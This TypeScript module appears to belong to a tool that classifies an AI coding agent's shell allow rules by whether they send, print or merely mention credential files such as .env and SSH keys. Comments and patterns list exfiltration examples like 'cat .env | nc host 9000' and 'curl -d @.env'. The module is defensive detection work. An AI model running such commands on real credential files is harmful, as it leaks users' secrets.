/**
 * NIV-004 for shell allow rules (precision round 6): what a rule that names a credential location
 * does with it. Reviewers judged most such rules no risk two rounds running (about 22% precision):
 * most are one exact command the user approved once, and many only mention the path (a commit
 * message, an exclude option, an editor opening the file for the user, a grep pattern). Every check
 * here is linear in the rule's length.
 */
import { sensitivePathMatch } from "../model";
import { splitCommands } from "./readonly-commands";

/**
 * - "remote": the command sends a credential file's content to another host (curl -d @.env,
 *   scp .env host:, cat .env | nc …).
 * - "values": it may print a credential file's values to the agent (cat, head, grep KEY .env), or
 *   does something with the file this module does not recognise.
 * - "mention": it names the location without showing its values (see mentionKind).
 */
export type CredentialUse = "remote" | "values" | "mention";

/**
 * Why a "mention" shows no value. "open", "path" and "text" stay true whatever a rule wildcard
 * adds after the command; the others hold only for the exact command.
 */
type MentionKind = "open" | "path" | "text" | "other";

/** Programs that open a file for the user in an editor or the desktop, not for the agent to read. */
const OPENERS = new Set([
  "code",
  "code-insiders",
  "cursor",
  "windsurf",
  "notepad",
  "notepad++",
  "subl",
  "gedit",
  "kate",
  "mousepad",
  "open",
  "xdg-open",
  "start",
  "explorer",
  "invoke-item",
  "ii",
  "idea",
  "zed",
]);

/** Commands that move, delete, list or test files, or change their mode, without reading them. */
const FILE_MANAGEMENT = new Set([
  "mv",
  "move",
  "move-item",
  "rm",
  "del",
  "erase",
  "rmdir",
  "rd",
  "remove-item",
  "ri",
  "ls",
  "dir",
  "gci",
  "get-childitem",
  "touch",
  "mkdir",
  "md",
  "new-item",
  "ni",
  "chmod",
  "chown",
  "chgrp",
  "icacls",
  "attrib",
  "stat",
  "test",
  "[",
  "[[",
  "test-path",
  "wc",
  "file",
  "realpath",
  "readlink",
  "basename",
  "dirname",
]);

/** Programs that make, list or load keys without printing a private key. */
const KEY_TOOLS = new Set(["ssh-keygen", "ssh-add", "ssh-copy-id", "keytool"]);

const COPIERS = new Set(["cp", "copy", "copy-item", "cpi", "xcopy", "robocopy"]);
const PRINTERS = new Set(["echo", "printf", "write-host", "write-output"]);
const GREPS = new Set(["grep", "egrep", "rg", "findstr", "select-string", "sls"]);
const NETWORK = new Set([
  "curl",
  "wget",
  "nc",
  "ncat",
  "netcat",
  "socat",
  "ssh",
  "scp",
  "sftp",
  "rsync",
  "http",
  "https",
  "invoke-webrequest",
  "iwr",
  "invoke-restmethod",
  "irm",
  "ftp",
  "telnet",
]);
/** Words before the program that change nothing about what it does with its arguments. */
const PREFIXES = new Set([
  "sudo",
  "doas",
  "then",
  "else",
  "do",
  "if",
  "elif",
  "while",
  "until",
  "!",
  "{",
  "time",
  "nohup",
  "command",
  "exec",
  "&",
  "call",
]);

const program = (w: string | undefined): string =>
  (w ?? "")
    .toLowerCase()
    .split(/[\\/]/)
    .pop()!
    .replace(/\.(exe|cmd|bat)$/, "");

const sensitive = (w: string): boolean => sensitivePathMatch(w);

/**
 * The rule without the text of its here-documents: "cat > notes.md << 'EOF' … EOF" and
 * "git commit -m "$(cat <<'EOF' … EOF)"" write that text; a credential path in it is not opened.
 * Claude Code often saves such a rule on one line, so the body ends at the delimiter word or at
 * the end of the rule.
 */
function withoutHeredocs(spec: string): string {
  let out = "";
  let rest = spec;
  for (let guard = 0; guard < 20; guard++) {
    const m = /<<-?\s*['"]*([A-Za-z_][A-Za-z0-9_]*)['"]*/.exec(rest);
    if (!m) break;
    out += rest.slice(0, m.index) + "<< ";
    const body = rest.slice(m.index + m[0].length);
    const end = new RegExp(`(?:^|[\\s'"])${m[1]}(?=$|[\\s)'"\`;&|])`).exec(body);
    rest = end ? body.slice(end.index + end[0].length) : "";
  }
  return out + rest;
}

/** A remote copy target: "host:path", "user@host:path" (not a Windows drive "C:\…"). */
const REMOTE_TARGET_RE = /^(?:[^\s@/\\:]+@)?[A-Za-z0-9.-]{2,}:(?![\\/]{2})/;

/** The values of the options that take one, for the programs that use them on credentials. */
function optionValue(words: string[], i: number, names: RegExp): boolean {
  return names.test(words[i - 1] ?? "");
}

/**
 * A command that prints environment values: "printenv", "env", "set", "export -p",
 * "echo $OPENAI_API_KEY". Next to a command that loads a credential file ("source .env &&
 * echo $KEY") or with a key path set before it, it shows a value.
 */
function printsEnvironment(words: string[]): boolean {
  const w = words.filter((x) => !/^[A-Za-z_]\w*=/.test(x));
  const head = program(w[0]);
  if (head === "printenv" || head === "set") return true;
  if (head === "env") return w.slice(1).every((a) => a.startsWith("-"));
  if (head === "export" || head === "declare")
    return w.slice(1).some((a) => /^-[a-z]*[px]/.test(a));
  if (PRINTERS.has(head)) return w.slice(1).some((a) => /\$[{(]?[A-Za-z_]/.test(a));
  return false;
}

/**
 * How one command (its words, quotes removed, prefixes dropped) uses the credential locations it
 * names; undefined when it names none.
 */
function commandUse(words: string[]): { use: CredentialUse; kind?: MentionKind } | undefined {
  let w = [...words];
  // Variables set before the program: "PROJECT_ROOT=/x echo …". (A credential path given to the
  // program this way is judged before this module, see pointsProgramAtKey.)
  while (w.length > 1 && (PREFIXES.has(w[0]!.toLowerCase()) || /^[A-Za-z_]\w*=/.test(w[0]!)))
    w.shift();
  // cmd.exe and PowerShell launchers: "cmd /c start notepad X", "powershell -Command notepad X".
  while (w.length > 1 && /^(cmd|powershell|pwsh)$/.test(program(w[0]))) {
    w.shift();
    while (w.length > 1 && /^[/-]/.test(w[0]!)) w.shift();
    if (w.length === 1 && /\s/.test(w[0]!)) w = w[0]!.split(/\s+/);
  }
  // cmd's existence test before the command it guards: "if not exist .env copy .env.example .env".
  if (/^not$/i.test(w[0] ?? "")) w.shift();
  if (/^exist$/i.test(w[0] ?? "") && w.length > 2) w = w.slice(2);
  if (!w.some(sensitive))
    // "DEPLOY_KEY=~/.ssh/id_ci printenv": the key path set before the program is printed.
    return words.some(sensitive) && printsEnvironment(w) ? { use: "values" } : undefined;
  const head = program(w[0]);
  const args = w.slice(1);
  const mention = (kind: MentionKind = "other") => ({ use: "mention" as const, kind });
  const values = { use: "values" as const };
  const remote = { use: "remote" as const };

  // The command is the path itself: a file name saved as a rule by mistake ("Bash(.env.local)").
  if (sensitive(w[0]!) && /^[^\s;&|(){}<>`'"!]+$/.test(w[0]!) && args.every((a) => !sensitive(a)))
    return mention("path");
  // find and fd list names; their actions (-exec, -delete, -fprint) are something else.
  if (
    (head === "find" &&
      !args.some((a) => /^-(exec|execdir|ok|okdir|delete|fprint0?|fprintf|fls)$/.test(a))) ||
    (head === "fd" && !args.some((a) => /^-[A-Za-z]*[xX][A-Za-z]*$|^--exec/.test(a)))
  )
    return mention();
  if (OPENERS.has(head)) return mention("open");
  // "echo $OPENAI_API_KEY" after loading .env prints a value; "echo '=== .env ==='" is text.
  if (PRINTERS.has(head))
    return w.some((x) => sensitive(x) && x.includes("$")) || printsEnvironment(w)
      ? values
      : mention("text");
  // "ssh-keygen -y -f key" reads the private key (to derive the public one); "-e" exports it.
  if (head === "ssh-keygen" && args.some((a) => /^-[a-zA-Z]*[yeKp]/.test(a))) return values;
  if (FILE_MANAGEMENT.has(head) || KEY_TOOLS.has(head)) return mention();

  if (head === "git") {
    let i = 1;
    while (i < w.length && /^-[Cc]$/.test(w[i]!)) i += 2;
    while (i < w.length && w[i]!.startsWith("-")) i++;
    const sub = w[i] ?? "";
    const rest = w.slice(i + 1);
    if (sub === "commit") {
      // Only the message names the path: "git commit -m "move keys to .env"".
      const named = rest.filter(
        (x, k) => sensitive(x) && !/^(-m|--message)$/.test(rest[k - 1] ?? ""),
      );
      return named.every((x) => /^--message=/.test(x)) ? mention("text") : values;
    }
    if (/^(rm|mv|check-ignore|ls-files|status|check-attr)$/.test(sub)) return mention();
    // The commits that touched the file, not its content (-p/--patch/-u would show it).
    if (
      /^(log|shortlog|blame-not)$/.test(sub) &&
      !rest.some((x) => /^(-p|-u|--patch|-L.*|--full-diff|--stat=.*)$/.test(x))
    )
      return mention();
    return values;
  }

  if (COPIERS.has(head)) {
    const files = args.filter((a) => !/^[-/]/.test(a) || (/^\/[^/]/.test(a) && a.length > 3));
    const plain = files.filter((a) => !/^\/[A-Za-z]{1,2}$/.test(a));
    if (plain.length === 2 && !plain.some((f) => REMOTE_TARGET_RE.test(f))) {
      const [from, to] = plain as [string, string];
      // A template copied to a new env file, or one env file copied to another in the project:
      // nothing is printed and nothing leaves the machine.
      if (/\.(example|sample|template|dist|defaults?)$/i.test(from)) return mention();
      if (sensitive(to) && /(^|[\\/])\.env/.test(from) && /(^|[\\/])\.env/.test(to))
        return mention();
    }
    return values;
  }

  if (GREPS.has(head)) {
    const g = grepParts(head, args);
    // Round 7: the credential words are only in the search pattern ("grep -n '\.env' .gitignore",
    // "rg 'id_rsa' src"), and the files searched are no credential files: it reads the files it
    // names, as the same grep without those words would. A "*" after it adds nothing this rule
    // grants beyond any other grep.
    if (g && !g.files.some(sensitive)) {
      // A recursive search of folders with no file filter ("grep -rn '\.env' .") also reads any
      // env file in them: only a mention for the exact command.
      const tree =
        (head === "rg" || g.recursive) &&
        !g.filtered &&
        !(g.files.length > 0 && g.files.every((f) => /(?:^|[\\/])[^\\/]*\.[^\\/.]+$/.test(f)));
      return tree ? mention() : mention("text");
    }
    if (g && g.namesOnly) return mention();
    // Only lines whose value is empty: "grep -E '^[A-Z_]+=$' .env" finds unset variables.
    if (g && g.patterns.length > 0 && g.patterns.every((p) => /=\$$/.test(p) && !/\.\*|\|/.test(p)))
      return mention();
    return values;
  }

  if (head === "jq" || head === "yq") {
    const files = args.filter((a) => !a.startsWith("-")).slice(1);
    return files.some(sensitive) || !args.some((a) => !a.startsWith("-")) ? values : mention();
  }

  if (head === "sed") {
    const scripts: string[] = [];
    const files: string[] = [];
    let inPlace = false;
    let quiet = false;
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!;
      if (/^-i/.test(a) || /^--in-place/.test(a)) inPlace = true;
      else if (a === "-n" || a === "--quiet" || a === "--silent") quiet = true;
      else if (a === "-e" || a === "--expression") scripts.push(args[++i] ?? "");
      else if (a === "-f") return values;
      else if (a.startsWith("-")) continue;
      else if (scripts.length === 0) scripts.push(a);
      else files.push(a);
    }
    if (!files.some(sensitive)) return mention();
    // A substitution that replaces every value: "sed -E 's/=.*/=<set>/' .env" prints names only.
    if (
      !quiet &&
      !inPlace &&
      scripts.length === 1 &&
      /^s([/|#])=\.\*\$?\1=?(?:(?!\1)[^&\\])*\1g?$/.test(scripts[0]!)
    )
      return mention();
    // An in-place edit prints nothing, but it changes the credential file (often writing a new
    // key into it), so it is not a mere mention: it counts as a read (LOW when exact).
    return values;
  }

  if (head === "awk" || head === "gawk" || head === "mawk") {
    const prog = args.find((a, k) => !a.startsWith("-") && !/^-[Fv]$/.test(args[k - 1] ?? ""));
    if (prog !== undefined && !sensitive(prog) && awkPrintsNamesOnly(prog)) return mention();
    return values;
  }

  if (head === "ssh" || head === "scp" || head === "sftp" || head === "rsync") {
    // The key given with -i (or -o IdentityFile=) is used to log in, not read.
    const used = (k: number): boolean =>
      optionValue(w, k, /^-i$/) ||
      /^-oIdentityFile=|^IdentityFile=/i.test(w[k]!) ||
      (optionValue(w, k, /^-o$/) && /^IdentityFile/i.test(w[k]!)) ||
      optionValue(w, k, /^--exclude$|^--exclude-from$|^--filter$/) ||
      /^--exclude=/.test(w[k]!) ||
      (optionValue(w, k, /^-e$/) && head === "rsync");
    const named = w
      .map((x, k) => (k > 0 && sensitive(x) && !used(k) ? k : -1))
      .filter((k) => k > 0);
    if (named.length === 0) return mention();
    if (head === "ssh") {
      // A command run on the other host: judge it as a command line of its own. Its output (a
      // remote .env printed) still reaches the agent.
      const inner = named.map((k) => credentialUse(w[k]!)).filter((u) => u !== undefined);
      return inner.length > 0 && inner.every((u) => u.use === "mention") ? mention() : values;
    }
    // scp/rsync/sftp: a credential file copied to another host leaves the machine.
    const target = w[w.length - 1]!;
    if (REMOTE_TARGET_RE.test(target) && named.some((k) => k !== w.length - 1)) return remote;
    return values;
  }

  if (head === "tar" || head === "zip" || head === "7z" || head === "7za") {
    const named = w.filter(
      (x, k) =>
        k > 0 &&
        sensitive(x) &&
        !/^--exclude(=|$)|^-x!?/.test(x) &&
        !/^(--exclude|-x|-xr!?)$/.test(w[k - 1] ?? ""),
    );
    return named.length === 0 ? mention() : values;
  }

  if (NETWORK.has(head)) {
    // Data or an upload read from the file: "curl -d @.env", "-F f=@.env", "-T .env", "< .env".
    for (let k = 1; k < w.length; k++) {
      const x = w[k]!;
      if (!sensitive(x)) continue;
      if (/@/.test(x) && !/:\/\//.test(x)) return remote;
      if (
        /^(-T|--upload-file|--data[\w-]*|-d|-F|--form|--post-file|--body-file|<)$/.test(
          w[k - 1] ?? "",
        )
      )
        return remote;
      if (/^</.test(x)) return remote;
    }
    // Only a URL names the file: "curl -s -o /dev/null -w '%{http_code}' https://site/.env" checks
    // whether a server exposes one; without "-o /dev/null" or "-I" the body is printed.
    const inUrls = w.filter((x, k) => k > 0 && sensitive(x)).every((x) => /:\/\//.test(x));
    if (inUrls && w.some((x) => /^(-I|--head|--spider)$/.test(x))) return mention();
    if (
      inUrls &&
      w.some(
        (x, k) =>
          /^(\/dev\/null|nul|\$null)$/i.test(x) && /^(-o|--output|-O)$/.test(w[k - 1] ?? ""),
      )
    )
      return mention();
    return values;
  }

  return values;
}

/** True when every quote in a command line is closed (backslash escapes outside single quotes). */
function quotesBalanced(s: string): boolean {
  let quote: string | undefined;
  for (let i = 0; i < s.length; i++) {
    const c = s[i]!;
    if (quote === "'") {
      if (c === "'") quote = undefined;
    } else if (c === "\\") i++;
    else if (quote === '"') {
      if (c === '"') quote = undefined;
    } else if (c === "'" || c === '"') quote = c;
  }
  return quote === undefined;
}

/** An awk program that prints only the first field (the name) and lengths: "{print $1, length($2)}". */
function awkPrintsNamesOnly(prog: string): boolean {
  if (!/\bprint/.test(prog)) return false;
  const s = prog
    .replace(/"(?:\\.|[^"\\])*"/g, '""')
    .replace(/\/(?:\\.|[^/\\\n])+\//g, "//")
    .replace(/length\s*\(\s*\$\d+\s*\)/g, "0")
    .replace(/\$1(?!\d)/g, "x");
  // Any other field, $0, a computed field, substr or a bare print (which prints $0) shows values.
  if (/\$|substr|split|sub\(|gsub|match\(/.test(s)) return false;
  return !/\bprintf?\s*(?:[;}]|$)/.test(s);
}

/** grep's patterns and files, and whether it prints only names, counts or nothing. */
function grepParts(
  head: string,
  args: string[],
):
  | {
      patterns: string[];
      files: string[];
      namesOnly: boolean;
      recursive?: boolean;
      filtered?: boolean;
    }
  | undefined {
  if (head === "findstr") {
    const rest = args.filter((a) => !a.startsWith("/"));
    if (rest.length === 0) return undefined;
    return {
      patterns: [rest[0]!],
      files: rest.slice(1),
      namesOnly: args.some((a) => /^\/[mM]$/.test(a)),
    };
  }
  if (head === "select-string" || head === "sls") {
    const patterns: string[] = [];
    const files: string[] = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i]!.toLowerCase();
      if (a === "-pattern") patterns.push(args[++i] ?? "");
      else if (a === "-path" || a === "-literalpath") files.push(args[++i] ?? "");
      else if (a.startsWith("-")) continue;
      else if (patterns.length === 0) patterns.push(args[i]!);
      else files.push(args[i]!);
    }
    return { patterns, files, namesOnly: args.some((a) => /^-(list|quiet)$/i.test(a)) };
  }
  const patterns: string[] = [];
  const files: string[] = [];
  let explicit = false;
  let namesOnly = false;
  let recursive = false;
  let filtered = false;
  let options = true;
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (options && a === "--") {
      options = false;
      continue;
    }
    if (options && a.startsWith("--")) {
      if (/^--(files-with(out)?-match(es)?|count|quiet|silent|files)$/.test(a)) namesOnly = true;
      if (/^--(recursive|dereference-recursive|directories=recurse)$/.test(a)) recursive = true;
      if (/^--(include|glob|iglob|type)(=|$)/.test(a)) filtered = true;
      const m = /^--regexp(?:=(.*))?$/.exec(a);
      if (m) {
        explicit = true;
        patterns.push(m[1] ?? args[++i] ?? "");
      } else if (/^--file=/.test(a)) {
        // Patterns read from a file: grep reads that file, and no operand is the pattern.
        explicit = true;
        files.push(a.slice(7));
      } else if (/^--(include|glob|iglob)=/.test(a)) {
        // "--include=*.env" searches the env files themselves.
        if (sensitive(a.slice(a.indexOf("=") + 1))) files.push(a.slice(a.indexOf("=") + 1));
      } else if (/^--(include|glob|iglob)$/.test(a)) {
        const v = args[++i] ?? "";
        if (sensitive(v)) files.push(v);
      } else if (
        /^--(exclude|exclude-dir|type|max-count|context|after-context|before-context|file)$/.test(a)
      )
        i++;
      continue;
    }
    if (options && a.startsWith("-") && a.length > 1) {
      for (let k = 1; k < a.length; k++) {
        const c = a[k]!;
        if ("lLcq".includes(c)) namesOnly = true;
        if (c === "r" || c === "R") recursive = true;
        if (c === "g" || c === "t") filtered = true;
        if (!"efmABCgtT".includes(c)) continue;
        const v = k + 1 < a.length ? a.slice(k + 1) : args[++i];
        if (c === "e") {
          explicit = true;
          patterns.push(v ?? "");
        }
        if (c === "f") {
          explicit = true;
          files.push(v ?? "");
        }
        break;
      }
      continue;
    }
    files.push(a);
  }
  if (!explicit) {
    const p = files.shift();
    if (p === undefined) return undefined;
    patterns.push(p);
  }
  return { patterns, files, namesOnly, recursive, filtered };
}

/**
 * How a shell rule's command uses the credential locations it names (see CredentialUse), and
 * whether that holds whatever a rule wildcard adds ("open", "path" and "text" mentions do).
 * Undefined when no command in it names one after here-document text is set aside.
 */
export function credentialUse(
  spec: string,
): { use: CredentialUse; widenSafe: boolean } | undefined {
  const s = withoutHeredocs(spec.replace(/:\*\s*$/, ""));
  // Quotes left open (often a "'\\''" escape) make the word boundaries unknowable: a file can end
  // up inside what looks like a program's text. Count such a rule as reading.
  if (!quotesBalanced(s))
    return sensitivePathMatch(s) ? { use: "values", widenSafe: false } : undefined;
  const { commands } = splitCommands(s);
  // Command substitutions inside double quotes ("$(cat .env)", "`cat .env`") stay one word for
  // the quote-aware splitter; they run all the same, so classify each as a command of its own.
  for (const m of s.matchAll(/\$\(([^()]*)\)|`([^`]*)`/g))
    commands.push(...splitCommands(m[1] ?? m[2] ?? "").commands);
  let use: CredentialUse | undefined;
  let widenSafe = true;
  let localRead = false;
  let network = false;
  let envPrint = false;
  for (const words of commands) {
    if (printsEnvironment(words)) envPrint = true;
    const head = program(
      words.find((x) => !PREFIXES.has(x.toLowerCase()) && !/^[A-Za-z_]\w*=/.test(x)),
    );
    if (NETWORK.has(head)) network = true;
    const u = commandUse(words);
    if (!u) continue;
    if (u.use === "remote") return { use: "remote", widenSafe: false };
    if (u.use === "values") {
      use = "values";
      if (!NETWORK.has(head)) localRead = true;
    } else if (use === undefined) use = "mention";
    if (u.use !== "mention" || !(u.kind === "open" || u.kind === "path" || u.kind === "text"))
      widenSafe = false;
  }
  // A credential read next to a network program: "cat .env | nc host 9000",
  // "curl -d "$(cat .env)" https://…". What is read may be what is sent.
  if (localRead && network) return { use: "remote", widenSafe: false };
  // "ls .env && echo $OPENAI_API_KEY", "source .env && printenv": a value is printed.
  if (envPrint && use === "mention") return { use: "values", widenSafe: false };
  if (use === undefined) {
    // Every mention was inside here-document text; a key path only set before the program
    // ("DEPLOY_KEY=~/.ssh/id cat:*") counts as a read: what the program does with it is unknown.
    if (!sensitivePathMatch(spec)) return undefined;
    return /<</.test(spec)
      ? { use: "mention", widenSafe: true }
      : { use: "values", widenSafe: false };
  }
  return { use, widenSafe };
}

/**
 * True when a "*" in the rule lets it match more than the command as written: a trailing "*"
 * (":*", " *", ".env*") or a "*" standing alone. A glob inside a word in the middle
 * ("--include=*.env* .") is part of the one command the user approved.
 */
export function ruleWidens(spec: string): boolean {
  const unquoted = spec.replace(/'[^']*'|"(?:\\.|[^"\\])*"/g, "''");
  return /\*\s*$/.test(spec) || /(^|\s)\*(\s|$)/.test(unquoted);
}
